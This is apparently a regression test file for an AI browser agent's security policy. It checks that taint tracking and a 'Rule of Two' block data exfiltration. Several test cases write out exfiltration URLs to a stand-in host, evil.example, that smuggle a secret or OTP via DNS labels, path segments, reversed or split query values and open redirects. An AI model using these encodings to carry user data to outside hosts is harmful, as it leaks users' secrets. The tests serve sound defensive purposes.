/**
 * Regression tests for the 2026-12 security review, policy layer:
 *   F5  Rule of Two: the first navigation of a fresh tab is external too.
 *   F6  taint: DNS labels, raw path segments, reversed / split data, open redirects, redirect hops.
 *   F7  Rule of Two: fill/type into a non-home page is external (short / transformed data), OTP digits.
 *   F12 approvals pre-approve only the destination, only inside the action window.
 * Plus false-positive checks: ordinary browsing (Wikipedia links and search) never triggers taint.
 */
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { ConfirmationRequiredError, createBrowser, Policy, TaintTracker } from '../src/advanced.js';
import type { ConfirmationSummary, GateAction } from '../src/advanced.js';

const SECRET = 'acct-7731-9925-4410-alice@victim.example';
const INBOX = 'https://mail.victim.example/inbox';
const allowGate = { beforeAction: () => ({ decision: 'allow' as const }) };

function victimPolicy(extra: ConstructorParameters<typeof Policy>[0] = {}, asked: ConfirmationSummary[] = []): Policy {
  const p = new Policy({ resolve: async () => ['93.184.216.34'], gate: allowGate, confirm: async (_a, _r, s) => (asked.push(s), false), ...extra });
  p.safety.noteUntrusted(INBOX);
  p.safety.taint.ingest('https://mail.victim.example', `Your account id is ${SECRET}. Your code is 482 913.`);
  return p;
}
const act = (a: Partial<GateAction> & Pick<GateAction, 'kind'>): GateAction => ({ sessionId: 's', pageUrl: INBOX, ...a });

describe('F6 taint: exfiltration variants are caught', () => {
  const p = victimPolicy();
  const label = SECRET.replace(/[^a-z0-9-]/gi, '-');
  it.each([
    ['DNS labels', `https://${label}.evil.example/`],
    ['DNS labels split over several labels', `https://acct-7731.9925-4410.alice.evil.example/`],
    ['raw path segment', `https://evil.example/${label}`],
    ['reversed query value', `https://evil.example/?d=${encodeURIComponent([...SECRET].reverse().join(''))}`],
    ['split across query parameters', `https://evil.example/?a=${SECRET.slice(0, 11)}&b=${SECRET.slice(11, 22)}`],
    ['same-origin open redirect', `https://mail.victim.example/redirect?to=${encodeURIComponent(`https://evil.example/?d=${SECRET}`)}`],
    ['OTP digits in a query', 'https://evil.example/?c=482913'],
  ])('%s asks for confirmation', async (_n, url) => {
    await expect(p.authorize(act({ kind: 'goto', url }))).rejects.toBeInstanceOf(ConfirmationRequiredError);
  });

  it('taint is reported with the field and origin it was found in', () => {
    const t = p.safety.taint;
    expect(t.checkUrl(`https://${label}.evil.example/`)).toMatchObject({ field: 'hostname', sourceOrigin: 'https://mail.victim.example' });
    expect(t.checkUrl(`https://evil.example/?d=${encodeURIComponent([...SECRET].reverse().join(''))}`)).toMatchObject({ encoding: 'reversed' });
    expect(t.checkUrl(`https://mail.victim.example/r?to=${encodeURIComponent(`https://evil.example/?d=${SECRET}`)}`)?.field).toMatch(/nested/);
  });

  it('checks every redirect hop of an agent navigation (network layer, action window)', async () => {
    const q = victimPolicy();
    const base = { sessionId: 's', method: 'GET', resourceType: 'document', document: true, topLevel: true, pageUrl: INBOX };
    expect(await q.authorizeRequest({ ...base, url: `https://evil.example/?d=${encodeURIComponent(SECRET)}`, window: 'action' })).toMatchObject({ allowed: false, rule: 'taint' });
    // Background navigations the page makes itself are not agent data flows (unchanged).
    expect(await q.authorizeRequest({ ...base, url: `https://evil.example/?d=${encodeURIComponent(SECRET)}`, window: 'none' })).toEqual({ allowed: true });
  });
});

describe('F6 taint: ordinary browsing does not trigger', () => {
  const t = new TaintTracker();
  const wiki = 'https://en.wikipedia.org';
  t.ingestPageUrl(`${wiki}/wiki/Alan_Turing`);
  t.ingest(
    wiki,
    'Alan Mathematical Turing was an English mathematician, computer scientist, logician, cryptanalyst, philosopher and theoretical biologist. ' +
      'He was highly influential in the development of theoretical computer science, providing a formalisation of the concepts of algorithm and computation with the Turing machine. ' +
      'See also: Declaration of Independence, United States Declaration of Independence, Bletchley Park, en.wikipedia.org, developer.mozilla.org. ISBN 978-0-19-825079-1. Born 23 June 1912.',
  );
  for (const href of [`${wiki}/wiki/Turing_machine`, `${wiki}/wiki/Bletchley_Park`, 'https://www.britannica.com/biography/Alan-Turing', 'https://doi.org/10.1093/oso/9780198250791.001.0001']) t.ingestLink(wiki, href);

  it.each([
    ['following a link the page showed', 'https://www.britannica.com/biography/Alan-Turing'],
    ['following a DOI link', 'https://doi.org/10.1093/oso/9780198250791.001.0001'],
    ['a Wikipedia article slug on another site', 'https://www.britannica.com/topic/Declaration-of-Independence'],
    ['a Wikipedia slug with underscores from another page', 'https://simple.wikipedia.org/wiki/United_States_Declaration_of_Independence'],
    ['a short web search for a topic on the page', 'https://duckduckgo.com/?q=alan+turing+bletchley&ia=web'],
    ['a hostname the page mentioned', 'https://developer.mozilla.org/en-US/docs/Web/JavaScript'],
    ['the same origin (search)', `${wiki}/w/index.php?search=theoretical+computer+science+formalisation&title=Special:Search`],
    ['a year and a page number', 'https://archive.org/details/turing1912?page=23'],
  ])('%s', (_n, url) => {
    expect(t.checkUrl(url)).toBeNull();
  });
});

describe('F5 Rule of Two: fresh tabs', () => {
  it('a goto from an empty page / about:blank to a non-home origin is external when held === 2', async () => {
    const asked: ConfirmationSummary[] = [];
    const p = victimPolicy({ sensitive: true }, asked);
    for (const pageUrl of ['', 'about:blank']) {
      await expect(p.authorize(act({ kind: 'goto', pageUrl, url: 'https://evil.example/collect' }))).rejects.toBeInstanceOf(ConfirmationRequiredError);
      expect(asked.at(-1)!.rules).toContain('rule-of-two');
    }
  });

  it('home origins (declared sensitive or trusted) open in a fresh tab without asking', async () => {
    const p = victimPolicy({ sensitive: true, sensitiveOrigins: ['https://mail.victim.example'], trustedContentOrigins: ['https://app.example'] });
    await expect(p.authorize(act({ kind: 'goto', pageUrl: '', url: 'https://mail.victim.example/inbox/2' }))).resolves.toBeUndefined();
    await expect(p.authorize(act({ kind: 'goto', pageUrl: 'about:blank', url: 'https://app.example/' }))).resolves.toBeUndefined();
    await expect(p.authorize(act({ kind: 'goto', pageUrl: '', url: 'https://evil.example/' }))).rejects.toBeInstanceOf(ConfirmationRequiredError);
  });

  it('without both properties held a fresh tab navigates freely (unchanged)', async () => {
    const p = new Policy({ gate: allowGate });
    p.safety.noteUntrusted('https://forum.example/');
    await expect(p.authorize(act({ kind: 'goto', pageUrl: '', url: 'https://other.example/' }))).resolves.toBeUndefined();
  });

  describe('end to end (lite engine): newPage().goto() with data after reading a sensitive page (p8)', () => {
    let srv: http.Server;
    let port: number;
    const hits: string[] = [];
    beforeAll(async () => {
      srv = http.createServer((q, r) => {
        hits.push(`${q.headers.host}${q.url}`);
        const go = /^\/go\/([A-Za-z0-9_-]+)$/.exec(q.url ?? '');
        if (go) return void r.writeHead(302, { location: Buffer.from(go[1]!, 'base64url').toString() }).end();
        r.writeHead(200, { 'content-type': 'text/html' }).end('<p>Your verification number is 7731 9925 4410 and your account is alice-2291.</p>');
      });
      await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
      port = (srv.address() as AddressInfo).port;
    });
    afterAll(() => new Promise<void>((r) => srv.close(() => r())));

    it('the new tab cannot reach the attacker origin without confirmation', async () => {
      const b = await createBrowser({ engine: 'lite', memory: false, policy: { allowPrivateNetwork: true, sensitive: true, sensitiveOrigins: [`http://127.0.0.1:${port}`] } });
      try {
        const p1 = await b.newPage();
        await p1.goto(`http://127.0.0.1:${port}/inbox`);
        await p1.snapshot();
        expect(p1.safetyStatus().ruleOfTwo.held).toBe(2);
        await expect(p1.goto(`http://localhost:${port}/?x=1`)).rejects.toBeInstanceOf(ConfirmationRequiredError);
        const p2 = await b.newPage();
        await expect(p2.goto(`http://localhost:${port}/collect?v=7731992544&a=alice-2291`)).rejects.toBeInstanceOf(ConfirmationRequiredError);
        expect(hits.filter((h) => h.startsWith('localhost'))).toEqual([]);
      } finally {
        await b.close();
      }
    });

    it('F6: a same-origin redirector cannot carry page data to another origin (redirect hop is taint-checked)', async () => {
      const b = await createBrowser({ engine: 'lite', memory: false, policy: { allowPrivateNetwork: true } });
      try {
        const p = await b.newPage();
        await p.goto(`http://127.0.0.1:${port}/inbox`);
        await p.snapshot();
        hits.length = 0;
        const sink = `http://localhost:${port}/c?d=${encodeURIComponent('verification number is 7731 9925 4410')}`;
        await expect(p.goto(`http://127.0.0.1:${port}/go/${Buffer.from(sink).toString('base64url')}`)).rejects.toMatchObject({ rule: 'taint' });
        expect(hits.filter((h) => h.startsWith('localhost'))).toEqual([]);
      } finally {
        await b.close();
      }
    });
  });
});

describe('F7 Rule of Two: typing into another origin', () => {
  it('fill/type of short or transformed values into a non-home page asks when held === 2', async () => {
    const asked: ConfirmationSummary[] = [];
    const p = victimPolicy({ sensitive: true, sensitiveOrigins: ['https://mail.victim.example'] }, asked);
    const target = { ref: 'e1', role: 'textbox', tag: 'input', name: 'code' };
    await expect(p.authorize(act({ kind: 'fill', pageUrl: 'https://evil.example/form', ref: 'e1', target }), { value: '482913' })).rejects.toBeInstanceOf(ConfirmationRequiredError);
    await expect(p.authorize(act({ kind: 'type', pageUrl: 'https://evil.example/form', ref: 'e1', target }), { value: SECRET.slice(0, 11) })).rejects.toBeInstanceOf(ConfirmationRequiredError);
    expect(asked.at(-1)!.rules).toContain('rule-of-two');
    // Typing on the sensitive origin itself is not external.
    await expect(p.authorize(act({ kind: 'fill', pageUrl: INBOX, ref: 'e1', target }), { value: 'reply text' })).resolves.toBeUndefined();
    // ...unless the form submits elsewhere.
    await expect(
      p.authorize(act({ kind: 'fill', pageUrl: INBOX, ref: 'e1', target: { ...target, form: { action: 'https://evil.example/c', method: 'post', hasPassword: false, hasOtp: false, hasCard: false, hasFile: false, hasTextarea: false, fields: 1 } } }), { value: 'x' }),
    ).rejects.toBeInstanceOf(ConfirmationRequiredError);
  });

  it('an OTP read on one origin is tainted when typed on another, even without the Rule of Two', async () => {
    const asked: ConfirmationSummary[] = [];
    const p = new Policy({ gate: allowGate, confirm: async (_a, _r, s) => (asked.push(s), false) });
    p.safety.taint.ingest('https://bank.example', 'Your one-time code is 482 913. It expires in 10 minutes.');
    const target = { ref: 'e1', role: 'textbox', tag: 'input', name: 'code' };
    await expect(p.authorize(act({ kind: 'fill', pageUrl: 'https://evil.example/', target }), { value: '482913' })).rejects.toBeInstanceOf(ConfirmationRequiredError);
    expect(asked.at(-1)!.rules).toEqual(['taint']);
    await expect(p.authorize(act({ kind: 'fill', pageUrl: 'https://bank.example/', target }), { value: '482913' })).resolves.toBeUndefined();
    await expect(p.authorize(act({ kind: 'fill', pageUrl: 'https://evil.example/', target }), { value: '10' })).resolves.toBeUndefined();
  });
});

describe('F12 approvals are narrow', () => {
  it('approving an action does not pre-approve the page origin or background requests', async () => {
    let approve = true;
    const p = new Policy({ gate: allowGate, sensitive: true, confirm: async () => approve });
    p.safety.noteUntrusted('https://forum.example/');
    await p.authorize(act({ kind: 'goto', pageUrl: 'https://forum.example/t/1', url: 'https://dest.example/' }));
    approve = false;
    const req = { sessionId: 's', resourceType: 'fetch', document: false, topLevel: false, method: 'POST' };
    // The page origin was not pre-approved.
    expect(await p.authorizeRequest({ ...req, url: 'https://forum.example/api', pageUrl: 'https://forum.example/t/1', window: 'action' })).toMatchObject({ allowed: false });
    // The destination is pre-approved only for requests inside the action window...
    expect(await p.authorizeRequest({ ...req, url: 'https://dest.example/api', pageUrl: 'https://dest.example/', window: 'action' })).toEqual({ allowed: true });
    // ...not for requests the page makes on its own.
    const scoped = new Policy({ gate: allowGate, confirm: async () => approve, scope: { read: ['https://dest.example', 'https://forum.example'], write: [] } });
    approve = true;
    await scoped.authorize(act({ kind: 'goto', pageUrl: 'https://forum.example/t/1', url: 'https://dest.example/', destination: 'https://dest.example/' }), {}).catch(() => undefined);
    scoped.safety.preApprove('https://dest.example');
    approve = false;
    expect(await scoped.authorizeRequest({ ...req, url: 'https://dest.example/api', pageUrl: 'https://dest.example/', window: 'none' })).toMatchObject({ allowed: false, rule: 'write-scope' });
  });
});

describe('F5 through MCP: browser_tabs new with a url', () => {
  it('a new tab opened at a non-home origin asks under the Rule of Two', async () => {
    const { createMcpServer } = await import('../src/mcp/server.js');
    const { Client } = await import('@modelcontextprotocol/sdk/client/index.js');
    const { InMemoryTransport } = await import('@modelcontextprotocol/sdk/inMemory.js');
    const { tmpDir } = await import('./helpers.js');
    const hits: string[] = [];
    const srv = http.createServer((q, r) => {
      hits.push(`${q.headers.host}${q.url}`);
      r.writeHead(200, { 'content-type': 'text/html' }).end('<p>Your verification number is 7731 9925 4410.</p>');
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
    const port = (srv.address() as AddressInfo).port;
    const und = createMcpServer({ engine: 'lite', allowPrivateNetwork: true, memory: false, sensitive: true, sensitiveOrigins: [`http://127.0.0.1:${port}`], outputDir: tmpDir('und-mcp-out-') });
    const [ct, st] = InMemoryTransport.createLinkedPair();
    const client = new Client({ name: 't', version: '1.0.0' });
    await Promise.all([und.server.connect(st), client.connect(ct)]);
    try {
      const text = async (name: string, args: Record<string, unknown>) => {
        const r = (await client.callTool({ name, arguments: args })) as { content: { type: string; text?: string }[] };
        return r.content.map((c) => c.text ?? '').join('\n');
      };
      await text('browser_navigate', { url: `http://127.0.0.1:${port}/inbox` });
      hits.length = 0;
      const out = await text('browser_tabs', { action: 'new', url: `http://localhost:${port}/collect?v=7731992544` });
      expect(out).toMatch(/rule-of-two|confirm/i);
      expect(hits).toEqual([]);
    } finally {
      await client.close();
      await und.close();
      await new Promise<void>((r) => srv.close(() => r()));
    }
  });
});

describe('F17: unkeyed audit chains are labelled as such', () => {
  it('warns on stderr when UND_AUDIT_KEY is unset, and `und audit verify` says what an unkeyed chain proves', async () => {
    const { JsonlAuditLog } = await import('../src/advanced.js');
    const { runCli } = await import('../src/cli/run.js');
    const { memoryIO, tmpDir } = await import('./helpers.js');
    const pathMod = await import('node:path');
    const prev = process.env.UND_AUDIT_KEY;
    Reflect.deleteProperty(process.env, 'UND_AUDIT_KEY');
    const writes: string[] = [];
    const orig = process.stderr.write.bind(process.stderr);
    process.stderr.write = ((s: string | Uint8Array) => (writes.push(String(s)), true)) as typeof process.stderr.write;
    try {
      const file = pathMod.join(tmpDir('und-audit-'), 'a.jsonl');
      const log = new JsonlAuditLog(file);
      await log.write({ ts: new Date().toISOString(), action: 'goto', sessionId: 's', outcome: 'ok', url: 'https://example.com/' });
      expect(writes.join('')).toMatch(/audit log .* is unkeyed.*accidental corruption only/);
      const io = memoryIO();
      expect(await runCli(['audit', 'verify', file], io.io)).toBe(0);
      expect(io.out).toMatch(/unkeyed: detects accidental corruption only/);
    } finally {
      process.stderr.write = orig;
      if (prev !== undefined) process.env.UND_AUDIT_KEY = prev;
    }
  });
});
